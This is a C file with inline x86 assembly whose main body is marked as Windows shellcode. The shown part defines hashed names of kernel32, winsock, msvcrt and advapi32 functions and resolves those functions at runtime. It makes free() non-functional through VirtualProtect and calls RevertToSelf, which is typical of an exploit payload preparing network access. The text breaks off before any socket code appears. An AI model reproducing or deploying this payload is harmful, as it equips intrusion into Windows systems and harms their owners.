#include <stdio.h>
#include <malloc.h>
#ifdef Win32
#include <windows.h>
#endif

void
getprocaddr()
{
/*GLOBAL DEFINES*/
asm("
    .set KERNEL32HASH,0x000d4e88
    .set NUMBEROFKERNEL32FUNCTIONS,0x4
    .set VIRTUALPROTECTHASH, 0x38d13c
    .set GETPROCADDRESSHASH,0x00348bfa
    .set LOADLIBRARYAHASH, 0x000d5786
    .set GETSYSTEMDIRECTORYAHASH, 0x069bb2e6
    .set WS232HASH, 0x0003ab08
    .set NUMBEROFWS232FUNCTIONS,0x5
    .set CONNECTHASH, 0x0000677c
    .set RECVHASH, 0x00000cc0
    .set SENDHASH, 0x00000cd8
    .set WSASTARTUPHASH, 0x00039314
    .set SOCKETHASH, 0x000036a4
    .set MSVCRTHASH, 0x00037908
    .set NUMBEROFMSVCRTFUNCTIONS, 0x01
    .set FREEHASH, 0x00000c4e
    .set ADVAPI32HASH, 0x000ca608
    .set NUMBEROFADVAPI32FUNCTIONS, 0x01
    .set REVERTTOSELFHASH, 0x000dcdb4
");
/*START OF SHELLCODE*/
asm("
mainentrypoint:
    call geteip
geteip:
    pop %ebx
    movl %ebx,%esp
    subl $0x1000,%esp
    and $0xffffff00,%esp
    movl $NUMBEROFKERNEL32FUNCTIONS,%ecx
    lea KERNEL32HASHESTABLE-geteip(%ebx),%esi
    lea KERNEL32FUNCTIONSTABLE-geteip(%ebx),%edi
getkernel32functions:
    pushl (%esi)
    pushl $KERNEL32HASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4, %edi
    addl $4, %esi
    loop getkernel32functions
    movl $NUMBEROFMSVCRTFUNCTIONS,%ecx
    lea MSVCRTHASHESTABLE-geteip(%ebx),%esi
    lea MSVCRTFUNCTIONSTABLE-geteip(%ebx),%edi
getmsvcrtfunctions:
    pushl (%esi)
    pushl $MSVCRTHASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4, %edi
    addl $4, %esi
    loop getmsvcrtfunctions
    lea BUF-geteip(%ebx),%eax
    pushl %eax
    pushl $0x40
    pushl $50
    movl FREE-geteip(%ebx),%edx
    pushl %edx
    call *VIRTUALPROTECT-geteip(%ebx)
    movl FREE-geteip(%ebx),%edx
    movl $0xc3c3c3c3,(%edx)
    
    movl $NUMBEROFADVAPI32FUNCTIONS,%ecx
    lea ADVAPI32HASHESTABLE-geteip(%ebx),%esi
    lea ADVAPI32FUNCTIONSTABLE-geteip(%ebx),%edi
getadvapi32functions:
    pushl (%esi)
    pushl $ADVAPI32HASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4,%esi
    addl $4,%edi
    loop getadvapi32functions
    call *REVERTTOSELF-geteip(%ebx)